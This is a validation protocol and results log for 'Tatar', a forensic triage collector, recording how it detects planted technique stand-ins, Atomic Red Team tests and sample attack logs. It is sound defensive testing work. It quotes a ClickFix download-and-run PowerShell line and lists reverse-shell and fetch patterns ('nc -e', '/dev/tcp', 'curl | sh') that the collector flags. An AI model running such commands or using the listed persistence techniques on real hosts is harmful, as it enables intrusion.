# Real-host validation protocol

[Монгол](VALIDATION.mn.md) · [← README](../README.md) · [Tested on](TESTED.md)

The automated tests run on CI runners and on one workstation. This protocol is
the separate step that runs the collector on **real, different hosts**, writes
down what happened, and turns every disagreement into either a fix or a stated
limit. A result is only useful if someone else can repeat it, so every run
records the same things.

## Scope of a lab round

| Host | Why it matters |
|---|---|
| Windows 10/11 workstation (physical) | Real drivers, real user data, real AV |
| Windows VM, different build (for example Windows 10 22H2, or a Server evaluation image) | Different OS build, different default services |
| Kali Linux in VirtualBox | Debian family, desktop services, a VM environment |
| RHEL-family, Ubuntu, openSUSE and Arch-family hosts (done: see [Tested on](TESTED.md)) | Different package manager, init and log layout |

A round with fewer hosts is still recorded; the table in "Results" says which
hosts it covered, so no result is read as wider than it is.

## Before each run

1. Use a host you are allowed to test. Snapshot a VM first.
2. Note: OS and build, physical or virtual, language, user and privilege level,
   security software, and whether the machine is "quiet" or in daily use.
3. Download the release and **verify it** before running:
   `SHA256SUMS.txt`, and `gh attestation verify <file> --repo ochmunkh/Tatar-Triage`.
4. Write the output to a folder you can inspect; note free disk space.

## Runs

Each host is run twice: once unprivileged, once elevated (Administrator / `sudo`).

| Edition | Command |
|---|---|
| Windows | `powershell -NoProfile -ExecutionPolicy Bypass -File .\Tatar.ps1 -All -OutputPath <dir>` |
| Linux | `bash tatar-linux.sh --all --output <dir>` |

On the same host also run the repository tests and keep their summary lines:

| Edition | Commands |
|---|---|
| Windows | `tests\Invoke-Tests.ps1`, `tests\Test-Security.ps1 -Quick`, `tests\Test-Fuzz.ps1`, `tests\Test-Containment.ps1` (elevated) |
| Linux | `bash tests/run-tests.sh`, `bash tests/test-security.sh` (needs `strace`), `python3 tests/fuzz.py` |

## What to record for every run

- Exit code, duration, `Errors` and the module list from `summary.txt`.
- Every `WARN` and `ERROR` line of `tatar.log`, and whether each one is true.
- Peak memory and slowest modules (`moduleStatus`).
- `manifest_sha256.txt` verified against the files (`sha256sum -c` / `Get-FileHash`).
- Whether anything outside the output folder changed (new files, new
  processes left running, new firewall or registry entries).

## Checks against the host itself

The collector's claims are compared with an independent source on the same host:

| Collector says | Compare with |
|---|---|
| Listening ports and connections | `ss -tulpen` / `netstat -ano` |
| Processes and command lines | `ps -eo pid,ppid,args` / `Get-Process` |
| Services and their paths | `systemctl list-units` / `Get-Service`, `sc qc` |
| Accounts and administrators | `getent passwd`, `net user`, `net localgroup administrators` |
| Scheduled tasks, run keys, cron | the native tools |
| Findings | read each one: true lead, expected software, or false positive |

For each finding write one of: **true lead**, **expected on this host**,
**false positive (defect)**, **missed something I know is there (gap)**. A false
positive or a gap is filed as an issue with the evidence line that caused it.

## Acceptance

A host passes when all of these hold:

- Exit code 0 or 2, no `FAILED` module, `summary.json` valid against the schema.
- No module slower than the budget in its header; peak memory under 500 MB.
- The manifest verifies; nothing changed outside the output folder.
- Every false positive and every gap is either fixed, or written down in the
  limits of that edition.
- No secret from the host (token, password, key) appears in any output file.

## Results

The sections after this table are dated rounds. Each records what the version it names did and is kept as it was, not rewritten for later versions; the current figures are in the README's *Validation at a glance* and in [Tested on](TESTED.md).

One row per host and run. Keep the raw `summary.json` and `tatar.log` of each
run; they are the evidence for the row.

| Date | Host (OS, build, physical/VM) | Edition, version | Privilege | Exit | Duration | Findings (true / expected / false positive / gap) | Notes |
|---|---|---|---|---|---|---|---|
| 2026-11-18 | Windows 11 Pro 10.0.26300, physical workstation | Windows 1.8.0 | not elevated | 0 | 58 s | 39 findings: 0 true leads confirmed, 1 expected (`Admin` has no password requirement flag), most `obfscan` / `indicators` rows expected on a developer machine, 5 defects found | AnyDesk UTF-16 log unreadable; signed-URL credentials in MOTW finding; Defender services reported as user-writable; own tests flagged; bare powershell.exe flagged. All fixed in 1.8.1 |
| 2026-11-18 | same host | Windows 1.8.0 | elevated | 0 | 41 s | 41 findings; same causes; failed logons were local lock-screen typing (type 2, 127.0.0.1) | Defender false positive reproduced with ACLs readable |
| 2026-11-18 | Kali Rolling 6.19, VirtualBox VM | Linux 1.8.1 | root | 0 | 60 s | 0 findings, 0 WARN | No journal collected (gap); SUID walk 38 s of 60 s; "Network artifacts saved" untrue. Fixed in 1.8.2 |
| 2026-11-18 | same host | Linux 1.8.1 | not root | 0 | 21 s | 0 findings, 1 generic WARN | `/etc/shadow`, `/etc/sudoers`, `btmp` skipped without saying so. Fixed in 1.8.2 |
| 2026-11-18 | Windows Sandbox (clean Windows 11 Enterprise 10.0.26100, offline) x2 | Windows 1.8.1 | elevated (the Sandbox account is an administrator; a non-elevated run is not possible there) | 0 | 20-25 s | 2 findings on a clean system: the stock WMI SCM binding (defect, fixed in 1.8.2), and "1 local Administrators member" (policy, kept) | Reports `container=True` for the Sandbox |
| 2026-11-18 | Windows Sandbox (clean Windows 11 Enterprise 10.0.26100, offline) x2 | Windows 1.9.0 | elevated (the Sandbox account is an administrator) | 0 | 17-23 s | 1 finding on a clean system: `WDAGUtilityAccount` is the Sandbox's own administrator (expected there). The stock WMI binding finding of 1.8.1 is gone | 0 errors, all 33 modules `ok`; two runs give the same fingerprint (`tatar-diff`: 0 new, 0 resolved, 0 changed); manifest verifies (40/40 files), both JSONs validate. Section 29/30 print after 33 (cosmetic) |
| 2026-11-18 | Kali Rolling 6.19, VirtualBox VM | Linux 1.9.0 | not root | 0 | 28 s | 0 findings | Journal extracts present; `btmp`, `/etc/shadow`, `/etc/sudoers` named as limitations in `summary.json`; manifest verifies; found: the run's own scratch directory appeared in `timeline.csv` (fixed, unreleased) |
| 2026-11-18 | same host | Linux 1.9.0 | root | 0 | 27 s | 0 findings | Journal extracts present, SUID/SGID listed, 78 binaries hashed; SUID walk 18 s of 27 s (cold disk) |
| 2026-11-18 | Windows 11 Pro 10.0.26300, physical developer workstation | Windows 1.9.0 | not elevated | 0 | 80 s | 34 findings: 18 `obfscan` (the collector's own tests, installer copies, third-party scripts: expected), 8 `useractivity` (own build scripts: expected; two MUICache entries for an `xmrig` miner `.bat` that is no longer on disk and one for a Nexpose service script: left to the owner to confirm), 2 `motw`, 2 `rmm` (AnyDesk from an earlier test), 1 hosts file (own anti-phishing entries), 1 `indicators` (29,202 executables under Temp from a .NET single-file app), 2 `users` (an account with no password-required flag; Administrators member) | 0 errors, all modules `ok`. Gaps named: prefetch, shadow copies, other users' activity. Slowest: `obfscan` 31 s, `indicators` 27 s (fixed after this run, unreleased) |
| 2026-12-13 | Artix Linux 2024 (OpenRC, no systemd), kernel 6.10.6, VirtualBox VM | Linux 1.17.4 | not root, `--quick` | 0 | 3 s | 0 findings | `indicators` reported as AccessDenied, not as clean |
| 2026-12-13 | same host | Linux 1.17.4 | root, `--all` | 0 | 11 s | 1 finding, usually normal (`%wheel NOPASSWD` from the image) | pacman packages listed (`apps` failed on 1.17.3); `logs` NotAvailable: no auditd, syslog or persistent journal on the image |
| 2026-12-13 | Manjaro 22, kernel 6.1.1, VirtualBox VM | Linux 1.17.4 | not root, `--quick` | 0 | 3 s | 0 findings | `indicators` AccessDenied |
| 2026-12-13 | same host | Linux 1.17.4 | root, `--all` | 0 | 13 s | 2 findings, both usually normal (`%wheel NOPASSWD`, VirtualBox SUID helper) | All 18 modules finished; pacman packages listed |

## Technique-injection round (1.10.0)

Every earlier lab round ran on clean hosts and found nothing to find. This round does the opposite: it plants benign stand-ins for common techniques and records what the collector says. A stand-in is a copy of a system binary, a registry value or a file with the shape of the technique; none of it is malware, and nothing in it reaches a network.

| | Windows | Linux |
|---|---|---|
| Host | Windows Sandbox, clean Windows 11 Enterprise 10.0.26100, networking disabled, administrator | disposable container, root |
| Edition | `Tatar.ps1 -All` 1.10.0 | `tatar-linux.sh --all` 1.10.0 |
| Planted | 29 stand-ins | 14 stand-ins |
| Finding | 20 | 7 |
| Reported only (evidence collected, no finding) | 6 | 5 |
| Not collected or not covered | 2 | 1 |
| Not reproducible or not run | 1 | 1 |

The injection scripts are not part of the repository. They change the system on purpose, they refuse to run outside a throwaway machine, and a security tool's repository should not carry something that looks like a dropper to an antivirus engine.

### Windows

| ID | Technique | Stand-in | Result |
|---|---|---|---|
| W01 | T1547.001 | HKCU Run key to a user-writable executable | Reported only |
| W02 | T1547.001 | HKLM Run key to a user-writable executable | Reported only |
| W03 | T1547.001 | Startup-folder script | Reported only |
| W04 | T1053.005 | Scheduled task to a user-writable executable | Reported only |
| W05 | T1543.003 | Service whose binary is in a user-writable folder | Finding (privesc, indicators) |
| W06 | T1574.009 | Service with an unquoted path containing spaces | Finding (privesc) |
| W07 | T1569.002 | Service named like PsExec's | Finding (privesc, indicators) |
| W08 | T1546.003 | WMI event subscription (filter, consumer, binding) | Finding (lateral) |
| W09 | T1136.001 | New local account added to Administrators, no password given | Finding (users: administrators). A blank password is not visible: the password date is set when the account is created |
| W10 | T1136.001 | New local account with the password-not-required flag | Finding (users, Review, the 1.9.1 rule) |
| W11 | T1565.001 | hosts file overrides | Finding (network) |
| W12 | T1059.001 | Hidden, long-running powershell with -EncodedCommand | Finding (process) |
| W13 | T1218 | Process command line naming mshta, regsvr32, certutil | Finding (process) |
| W14 | T1059 | Office-named parent starting powershell | Finding (process, High) |
| W15 | T1219 | Portable remote-access client in a user-writable folder, with a connection trace | Finding (rmm: High, plus connection history) |
| W16 | T1036.007 | Double-extension executable written to the temp folder | Finding (indicators) |
| W17 | T1027 | Script using FromBase64String and IEX | Finding (obfscan) |
| W18 | T1204.002 | Document with Mark-of-the-Web | Reported only (a downloaded document is ordinary by design) |
| W18b | T1204.002 | Executable with Mark-of-the-Web | Finding (motw) |
| W19 | T1548.002 | AlwaysInstallElevated in HKLM and HKCU | Finding (privesc, High) |
| W20 | T1021.001 | Remote Desktop enabled (fDenyTSConnections = 0) | Not collected: the setting is not read |
| W21 | T1135 | Extra SMB share on a user-writable folder | Reported only |
| W22 | T1070.001 | Security and System logs cleared | Finding (eventlogs, High, event 1102) |
| W23 | T1110 | 25 failed logons | Not reproducible: the offline Sandbox cannot produce 4625 events |
| W24 | T1059 | Hidden powershell typed into the Run dialog | Finding (useractivity) |
| W25 | T1546.008 | Image File Execution Options debugger on sethc.exe | Finding (persistence, High) |
| W26 | T1547.004 | Winlogon Userinit extended | Finding (persistence, High) |
| W27 | T1546.010 | AppInit_DLLs set | Finding (persistence) |
| W28 | T1562.001 | Defender exclusion for a user-writable path | Not collected: Defender state and exclusions are not read |

### Linux

| ID | Technique | Stand-in | Result |
|---|---|---|---|
| L01 | T1053.003 | /etc/cron.d entry running a binary from /tmp | Reported only (cron findings need curl, wget, nc, base64 and similar in the command) |
| L02 | T1053.003 | Root crontab @reboot entry | Not run: the container has no crontab command |
| L03 | T1543.002 | systemd unit running a binary from /tmp | Reported only (units are listed, not judged) |
| L04 | T1098.004 | Extra authorized SSH key for root | Finding (sshkeys; raised for any root key, so it cannot tell this one from an expected one) |
| L05 | T1565.001 | /etc/hosts override | Finding (network) |
| L06 | T1136.001 | Second UID 0 account | Finding (users, High) |
| L07 | T1548.001 | SUID copy outside the usual directories | Finding (suid) |
| L08 | T1036 | Executables dropped in /tmp and /dev/shm | Finding (indicators, a count) |
| L09 | T1620 | Running process whose binary was deleted | Finding (process, High) |
| L10 | T1222.002 | World-writable script in /usr/local/bin | Not covered: the check walks /etc, /bin, /sbin, /usr/bin and /usr/sbin only |
| L11 | T1552.003 | Bash history with a download-and-run, setuid and netcat commands | Finding (bashhistory) |
| L12 | T1059 | Process command line naming nc -e and /dev/tcp | Reported only (the Linux process check judges deleted and volatile-path binaries, not command lines) |
| L13 | T1110 | 30 failed SSH logons (synthetic auth.log lines) | Reported only (the failed lines are in the report; the finding counts `lastb` only) |
| L14 | T1548.003 | sudoers drop-in with NOPASSWD | Reported only |

The Linux host is a container, so the collector also raised its `context` finding, as it should.

### What this found

Items 1 to 3 were implemented afterwards, except that the failed-logon count in item 3 still reads `lastb` only (see the second Linux run below); item 4 is by design.

1. **Autostart entries that point into a user-writable folder** (Run keys, Startup folder, scheduled tasks; cron and systemd units on Linux) produce no finding. The Windows persistence module is narrow on purpose, after a module that raised 144 findings of which 142 were noise. A rule limited to targets under `C:\Users\Public`, `C:\ProgramData`, the temp folders and Downloads, and not `AppData`, where OneDrive, Teams and most updaters live, is the version that stays quiet on an ordinary workstation.
2. **Windows reads neither Remote Desktop's state nor Defender's.** Real-time protection off and exclusions on user-writable paths are among the most common first moves of an intruder. Exclusions need Administrator to read; the collector would have to say so when it cannot.
3. **Linux process command lines are not judged** (`nc -e`, `/dev/tcp`, `bash -i`, `curl | sh`), although the Windows edition does. **The failed-logon finding counts `lastb` entries only**; the failed lines of `auth.log` (or the journal) are copied into the report but not counted. **sudoers `NOPASSWD`** is collected but not flagged. The **world-writable check** skips `/usr/local`.
4. By design and kept: a downloaded document with Mark-of-the-Web is not a finding (an executable is), an extra SMB share is listed but not flagged, and a blank password cannot be seen, because the collector never tries a logon.

### Limits of this round

A stand-in is not a real intrusion; a detection that passes here can still miss the real thing. The Sandbox is offline, so failed logons could not be produced there. Three of the first attempts were faults of the injection and not of the collector (a copied binary kept its old modification time, a copied Store alias would not start, a shell optimised away a command line), and were fixed in the injection before the numbers above.

### Second run, after the detections above (Linux)

The same 14 stand-ins, run again as root in a throwaway container with the new collector (nine modules; `lab/lab-linux.sh`, `lab/analyze.py`).

| ID | Before | After |
|---|---|---|
| L01 cron entry from /tmp | Reported only | Finding (Review) |
| L03 systemd unit from /tmp | Reported only | Finding (Review) |
| L10 world-writable script in /usr/local/bin | Not covered | Finding (Review) |
| L12 reverse-shell command line | Reported only | Finding (Review) |
| L14 sudoers NOPASSWD | Reported only | Finding (Review) |
| L02 root crontab | Not run | Not run (no crontab command in the container) |
| L04, L08, L11, L13 | Unchanged | Unchanged (L08's finding names the first 10 of the files only, so the stand-in is in the report, not in the finding text) |

Two things the run showed. A stand-in written as `sleep 1800 # ... /dev/tcp/...` has no such command line: the shell drops the comment and starts `sleep` directly, so no collector could see it; the stand-in was changed to `sleep 1800; : ...`, which keeps the text in the command line, and that one is found. And the collector found the command line of the shell that was running the check itself, which is expected when the text is on the command line. The collector's own process tree is skipped, so the patterns in its own source never produce a finding.

Failed logons from `auth.log` (L13) were still counted from `lastb` only. That gap was closed in the next round:

### Third run, after the auth-log count (Linux)

The same 14 stand-ins, run as root in a throwaway container (Ubuntu 24.04) with the console and auth-log changes. All 13 that could be planted are now a finding or named in a finding; L02 still could not be planted (no `crontab` command in the container).

| ID | Before | After |
|---|---|---|
| L13 30 failed SSH logons from one address | In the report only (`lastb` needs root and a `btmp` file) | Finding (Review, T1110): "Repeated failed SSH logons from <address>: N in the last 200 auth-log lines", raised for any address with ten or more |

The count reads the lines the module already collects, so it needs no extra privilege and no extra time. The threshold of ten is a starting point: a service account with a stale password can reach it without any attack.

## Atomic Red Team round (after 1.16.0)

The earlier rounds planted stand-ins written for this tool. This one ran tests written by someone
else: [Atomic Red Team](https://github.com/redcanaryco/atomic-red-team), the test library mapped
to ATT&CK. Tests were chosen for the techniques the collector claims, then filtered to ones that
run offline and need no downloaded binary: 60 Windows tests for 25 techniques and 30 Linux tests
for 12. Each run was `-All` (or `--all`) before the tests and again after them, and a test counts
as found when the second run raised a finding the first did not, with a technique of the test's
own family. Windows ran in Windows Sandbox as its administrator account; Linux in a disposable
container as root.

### Windows (60 tests)

| Result | Tests | Which |
|---|---|---|
| Finding | 8 | Security log cleared (T1685.005-1, -2, -4: one event 1102 finding); IFEO debugger on `calc.exe` (T1546.012-1); SilentProcessExit monitors on `notepad.exe` and `whoami.exe` (T1546.012-2, -3, after the check added in this round); a renamed payload with no signature in `Users\Public` (T1036-3); a decoded executable in temp (T1140-1, raised as an executable written to temp) |
| Reported only | 5 | Run keys to a missing file and to `calc.exe` under a Windows Security entry name (T1547.001-1, T1112-2), scripts in both Startup folders (T1547.001-4), scheduled tasks running `cmd.exe` (T1053.005-1, -2). All listed in the report; the collector judges these only when the target is in a user-writable folder |
| Missed, a check is missing | 15 | Winlogon `Shell`, `Userinit` and `Notify` under HKCU (T1547.004-1, -2, -3; only HKLM is read); `Lsa\OSConfig` security packages (T1547.005-2; only `Lsa` is read); WDigest `UseLogonCredential` (T1112-3); an `ms-settings` handler under HKCU for the fodhelper and ComputerDefaults UAC bypass (T1548.002-3, -4, -5); `RunOnceEx` (T1547.001-2); an AMSI provider key removed (T1685-17); the RDP port changed (T1021.001-2, -3); an encoded command kept in a registry value (T1027-3, T1059.001-10); `cmd.exe` copied to `ProgramData` (T1036-1) |
| Missed, nothing left to find | 17 | Commands that run and leave no file, key or process (T1027-2, T1059.001-17, -18, T1059.003-2, -3, -6, T1218.005-2, -10, T1218.011-8, -9, T1105-22, T1021.002-2); DNS query patterns, with no network in the Sandbox (T1071.004-1, -2, -3); Quick Assist, not installed (T1219-15); a hidden-extension view setting (T1112-1). Script-block logging and command lines in 4688 would have kept most of these; the logging-gap notes said both were off |
| The test did not do anything in the Sandbox | 15 | No LSASS dump was written (T1003.001-2, -13); remote host, share or WMI target needed (T1021.001-1, T1021.002-1, -4, T1047-4, -5, -6, T1053.005-3, T1105-11, -12); the service it changes does not exist (T1543.003-1, T1685-18); `bcdedit` refused (T1553.006-1); Defender is not running (T1685-19) |

### Linux (30 tests)

| Result | Tests | Which |
|---|---|---|
| Finding | 2 | SUID binaries in `/tmp` (T1548.001-1, -3) |
| Reported only | 6 | Cron files that only write to `/tmp` (T1053.003-2, -3), a systemd unit that touches marker files (T1543.002-1), `timestamp_timeout=-1` and `!tty_tickets` in sudoers (T1548.003-3, -5), `authorized_keys` rewritten unchanged (T1098.004-1, already a finding before the test) |
| Missed by design | 10 | A harmless line added to `.bashrc`, `.bash_profile` and `.shrc` (T1546.004-1, -2, -3; startup files are judged by pattern), shell scripts run from `/tmp` and gone or only counted (T1059.004-1, -5, -6), base64 decoding (T1140-5), `chmod` (T1222.002-1, -2, -3) |
| The test did not run | 4 | No `crontab` command (T1053.003-1); no history file to search (T1552.003-1, -2, -3) |
| Skipped | 8 | Deletes the whole filesystem (T1070.004-8), needs a remote host (T1105-3, -4, -5), FreeBSD only (T1140-6, T1543.002-2, T1548.001-2), opens an editor (T1548.003-1) |

### What this found

- **A hung helper stopped the collection (Windows, fixed).** T1546.012-3 puts a SilentProcessExit
  monitor on `whoami.exe`. Together with T1546.012-1 (`cmd.exe` as the debugger of `calc.exe`),
  `whoami` never exits: WER starts `cmd /c calc.exe`, which starts `cmd.exe calc.exe`, which waits
  for input. The run after the tests stopped at `sysinfo` for good. Helpers now run with a time
  limit and are left behind, not killed: terminating such a process makes the caller wait for the
  same monitor, which the second lab run showed, and killing would break AV-07. The third run
  finished in 75 seconds with two notes naming `whoami.exe`.
- **SilentProcessExit monitors were not read (Windows, added).** The IFEO check read only the
  `Debugger` value; T1546.012-2 and -3 were missed. They are now High when armed.
- **A cron job or unit that only wrote to `/tmp` was reported (Linux, fixed).** T1053.003-3 and
  T1543.002-1 were reported as starting a program from `/tmp` when they only redirect output or
  pass a path as an argument, which real jobs do every day. Only a program in a temp folder, or a
  script there handed to a shell or interpreter, is reported now.
- **A red Set-Acl error on a mapped output folder (Windows, fixed).**

Of the fifteen missing Windows checks, seven were added in 1.17.0 together with sudo credential
caching on Linux; the others were judged not worth their false-positive cost or are not
reachable (see the re-run below).

### Re-run with 1.17.0

The same 60 Windows tests in a fresh Sandbox, with the 1.17.0 collector:

| Result | Tests | Change |
|---|---|---|
| Finding | 16 | +8: Winlogon `Shell` and `Userinit` in HKCU (T1547.004-1, -2), WDigest (T1112-3), the `ms-settings` handler (T1548.002-3, -4, -5), `RunOnceEx` (T1547.001-2), the Startup-folder scripts (T1547.001-4, before reported only) |
| Reported only | 4 | Run keys to a missing file and to `calc.exe` (T1547.001-1, T1112-2), scheduled tasks running `cmd.exe` (T1053.005-1, -2) |
| Missed, a check is missing | 7 | Winlogon `Notify` (T1547.004-3, a Windows XP mechanism, left out), the AMSI provider key (T1685-17), the RDP port (T1021.001-2, -3), encoded commands kept in registry values (T1027-3, T1059.001-10), `cmd.exe` copied to `ProgramData` (T1036-1): each would cost more in false positives than it finds |
| Missed, nothing left to find | 17 | As above |
| The test did not do anything in the Sandbox | 16 | As above, and T1547.005-2: `Lsa\OSConfig` is writable only by TrustedInstaller, so the test's write failed even as administrator. The check reads it; the lab stand-in W42 uses `Lsa` |

On Linux, T1548.003-3 and -5 (`timestamp_timeout=-1`, `!tty_tickets`) moved from reported only
to Finding: 4 findings, 4 reported only, the rest as above.

### Limits

The Sandbox has no network, no Defender and no domain, so a quarter of the Windows tests could not
do what they are written to do. Each test ran once, for 20 seconds at most, and the second
collection followed straight after, so anything a test cleaned up after itself was not there to
find. The Linux tests ran in a container without systemd or cron running.

## Detection round (1.17.0)

One Sandbox stand-in for each check added in 1.17.0, in the same injection script as W01 to W40.
None runs: each is a registry value, a file of text, a service that is never started, a cleared
log or a local account.

| ID | Technique | Stand-in | Result |
|---|---|---|---|
| W41 | T1547.004 | Winlogon `Shell` in HKCU | Finding (persistence, High) |
| W42 | T1547.005 | A security package `tatarlabssp` with no DLL, in `Lsa` | Finding (persistence, High: the DLL is not there) |
| W43 | T1112 | WDigest `UseLogonCredential = 1` | Finding (persistence, High) |
| W44 | T1548.002 | `ms-settings\shell\open\command` under HKCU with an empty `DelegateExecute` | Finding (privesc, High) |
| W45 | T1547.001 | `RunOnceEx\0001\Depend` naming a DLL in `Users\Public` | Finding (persistence, Review) |
| W46 | T1547.001 | A `.vbs` in the all-users Startup folder | Finding (persistence, Review) |
| W47 | T1543.003 | A service whose binary path is `cmd.exe /c echo`, never started | Finding (persistence, High, from event 7045) |
| W48 | T1685.005 | The Application log cleared | Finding (eventlogs, High, event 104 naming Application and System) |
| W49 | T1098 | A local account added to Administrators | Finding (users, Review, from event 4732, named from the local account list) |

The first run missed W42 and the lab was at fault: the stand-in wrote to `Lsa\OSConfig`, which
only TrustedInstaller can write, and the failure was not caught. It now writes to `Lsa`. The first
run also showed the 4732 member as a bare SID, since Windows logs a local member by SID only; the
finding now names it from the local account list. The W05 service (from 1.10) is not in event 7045
because W22 clears the System log after it is created. With `-All` the run took 25 seconds.

The Defender check cannot be tried in the Sandbox, where Defender does not run. On the developer
workstation it read 300 detection events (the cap) and named the threats and paths Defender had
quarantined, with the action taken; the 7045 rule matched none of the 65 services installed there. On a second test workstation, 300 detection events made 97 threats: 88 that Defender had stopped, now Review, and 9 it had not (7 with no action event, 2 whose action failed), now High and listed first. Before 1.17.1 all ten findings there were stopped ones.

## Pilot on real machines (1.17.3, fixed in 1.17.4)

Runs on machines in ordinary use, each once as the logged-on user and once elevated. Every run finished without an error in one to two minutes. They found three faults, fixed after this round: Java 8's `{CAFEEFAC-...}` CLSIDs registered in HKCU as well as HKLM with the same server raised thousands of High findings because the COM hijack rule did not compare the two; the `IEX` pattern matched inside a longer identifier in a game's JavaScript; and IFEO entries that block a program were described as launching one.

**A developer workstation** with SQL Server Express, Oracle Database XE, a Laravel project (`composer create-project`, 9,107 files under `vendor`) and `npm install` (3,388 files under `node_modules`) added to WSL2, Docker Desktop, Java, Go, VirtualBox and Android Studio already there. No High finding came from any of them; SQL Server raised two Review findings (its Launchpad service's arguments, and its service SID added to Backup Operators), Oracle and Laravel none. Both SQL Server findings were fixed after this round: the unusual-binary-path rule now judges the executable rather than the whole command line, and an `S-1-5-80` service SID is resolved to `NT SERVICE\name` and marked as a service account. The round also found that `obfscan` read only the 100 newest script files per folder, so the fresh `node_modules` files pushed out every script the run before had flagged; package trees are now skipped and the cap is spent per subfolder rather than per folder.

## Lab round for the 1.17.4 fixes

Three stand-ins in the same Windows Sandbox injection script as W01 to W49, each for a fault found on machines in ordinary use:

| ID | Stand-in | Expected | Result |
|---|---|---|---|
| W50 | 300 CLSIDs registered in HKCU and HKLM, both naming the same server (the Java 8 shape) | No COM finding | None: "300 name the same server as the machine-wide one" in the report |
| W51 | One CLSID whose HKCU server differs from HKLM (`Users\Public`) | High | High |
| W52 | An older `IEX` script on the Desktop behind 300 fresh files in `node_modules` and 150 in a project folder | Finding | Review finding; `node_modules` named as not entered |

The other 49 stand-ins gave the same result as the 1.17.0 round. Run under 32-bit PowerShell on a developer PC with 4,026 per-user CLSID registrations, the COM rule raised nothing and read both registry views.

## A machine with a ClickFix attempt (1.17.6, fixed in 1.17.7)

One run, elevated, on a Windows 10 machine in ordinary use that had been the target of ClickFix lures. It finished without an error; it found the lures and read part of them wrong.

| What was on the host | 1.17.6 | 1.17.7 |
|---|---|---|
| `powershell iex(iwr <domain>/check -UseBasicParsing)` in RunMRU, typed into Win+R | Review | High: downloads and runs code |
| Defender `Trojan:Win32/SuspClickFix`, detected on a `conhost --headless cmd` line that mapped a WebDAV `@SSL` share and ran `rundll32`, removed | Review, in the usually-normal group | Review, needing attention: a command line was already running |
| Defender `PUA:` (severity Low) on a signing client, action recorded as `%%809` | High | Review: the action is read from its number and Low is not raised as High |
| A blocking hosts entry for a national e-signature API | Review | Review, with the name called out as a government/e-signature service |
| A scheduled task running a `.cmd` from ProgramData (an unofficial activator) | not raised | Review |
| `deleted`: 153 Recycle Bin items | 265 s, three quarters of the run | at most 30 s, the rest counted |

The lesson for this project: the usually-normal group, built from clean machines, put a real attack's trace in the lower half of the summary. A detection Defender "stopped" is history only when it was a file; on a command line it means the attacker's command had already started.

## Two more machines in ordinary use (fixed in 1.17.9)

Two Windows machines in ordinary use, run by their owners, administrator. Found: a per-user COM check that took 7.75 minutes on a profile with 4,208 per-user CLSIDs, now read through .NET (3,000 lab CLSIDs: 7.3 s); an office suite's 23 per-user COM registrations for one program raised as 23 Highs, now one (`Group-ComHijack`, lab stand-in W55); 14 file shares typed into Win+R raised as Reviews, now listed only (W56); a console paused by a selection (QuickEdit) read as a slow module, now logged. Real leads on the same machines - an activator excluded from Defender, a cracked installer Defender was told to allow, an account with no password, remote-access tools with connection history - stayed findings.

## Event log samples: EVTX-ATTACK-SAMPLES (1.17.9)

The eventlogs module was run against each file of the public EVTX-ATTACK-SAMPLES collection (278 `.evtx`, ATT&CK-labelled; GPL-3.0, kept outside this repository; commit `4ceed2f` of 2023-01-24, downloaded 2026-12-20 as a zip with SHA-256 `D46AC602147758ABA047B0276590A672F125EBDE8F7A61A757DD3580BE4A21AD`), with `Get-WinEvent` pointed at the file instead of the host's logs. This measures the event rules, not a detection rate: most samples are single techniques recorded on lab domains.

| | Files |
|---|---|
| Sysmon logs (Tatar does not read Sysmon) | 192 |
| Logs Tatar reads (Security, System, PowerShell, Defender, ...) | 86 |
| ... of which raised a finding | 28 |

Raised: log clearing (1102, 104), Defender detections in a Defender log, and services installed to run a shell. Most of the 86 that raised nothing are events Tatar does not judge on purpose (5145 share access, 4662 directory access, 4624 logons, MSSQL and BITS events): they belong to an event-log hunter such as Chainsaw or Hayabusa. Two gaps were real and are fixed: a service whose image path is a bare `cmd.exe` (two of three services in a named-pipe escalation sample), and 4104 script blocks were not read for the text indicators already applied to command lines (credential dump, encoded URL, URL to a bare public IP). Left for later, on purpose: obfuscated script blocks (string concatenation as in an Emotet sample; a gzip and base64 payload) and an LSASS dump written with MiniDumpWriteDump in a script block - each is a new rule, not a fix.

## Event log samples, second round (1.20.0)

The same method (the eventlogs module, `Get-WinEvent` pointed at each file), run inside Windows Sandbox and never on a host, on three sets kept outside this repository: EVTX-ATTACK-SAMPLES again; the hayabusa-sample-evtx collection (zip of 2026-12-31, SHA-256 `e400dddc510aaf58b6cb16512a432856032f6d84708e9e5ef7ae8bd6de39623c`; its own copy of EVTX-ATTACK-SAMPLES left out); and, for false positives, the clean Windows 11 and Windows Server 2022 domain controller logs of NextronSystems evtx-baseline v0.8.5 (Apache-2.0; `win11-client.tgz` SHA-256 `6caab839...0ff0202`, `win2022-ad.tgz` `dde89557...b34ec1`), limited to the channels Tatar reads.

| Set | Files Tatar reads | Raised a finding | What it shows |
|---|---|---|---|
| EVTX-ATTACK-SAMPLES | 86 | 32 (28 at 1.17.9) | The four rules added since then fired where expected (MiniDumpWriteDump and LSASS, the compressed stager in 4104, a service that runs a shell, an account added to Administrators); no file lost a finding |
| hayabusa: YamatoSecurity | 11 | 4 | Only log clearing (1102), left by whoever recorded the samples |
| hayabusa: DeepBlueCLI | 21 | 18 | The stager in 4688, services with an encoded command, Metasploit psexec services, Invoke-Obfuscation script blocks |
| hayabusa: EVTX-to-MITRE-Attack | 260 | 43 | Mostly log clearing; also services, stagers, LSASS dumps, Defender detections and changes to domain admin groups |
| Clean Windows 11 (evtx-baseline) | 7 channels | 1 file, 2 Review | Two accounts added to Administrators at setup; no High |
| Clean Windows Server 2022 DC (evtx-baseline) | 7 channels | 0 | |

No High finding came from the clean logs. A burst of failed logons (4625 x 2000) is raised by the sessions module, which a second, short run confirmed (Review). Missed, and real gaps: Kerberoasting (4769) and AS-REP roasting (4768), Zerologon (4742), password spraying with explicit credentials (4648), a PowerShell 2.0 downgrade (event 400), RDP session hijacking (4778), a BITS job in the Bits-Client log, PowerSploit command lines in 4688 and the encoding menu of Invoke-Obfuscation. Most are domain controller events; they are the input for a DC module after the feature freeze, each behind the precision gate.

## Destinations, WSL and a Linux stand-in lab (1.24.0)

**Destinations.** Host names that mean something on their own (mining pools, the Telegram bot API, anonymous paste and file-drop sites, tunnel endpoints, Tor) are matched in the Windows DNS cache and the Linux shell history, and mining-pool ports and a Tor listener in the connection tables. One case table (22 names, including look-alikes such as `telegram.org`, `notpastebin.com` and `mypool.com`) holds both editions to the same answer. A run on an ordinary Windows desktop raised nothing from these rules. In Windows Sandbox, W73 (a hosts entry that puts `api.telegram.org` in the DNS cache) raised `WIN-NET-EXFIL-SITE` and W74 (a listener on 127.0.0.1:9050) raised `WIN-NET-TOR`.

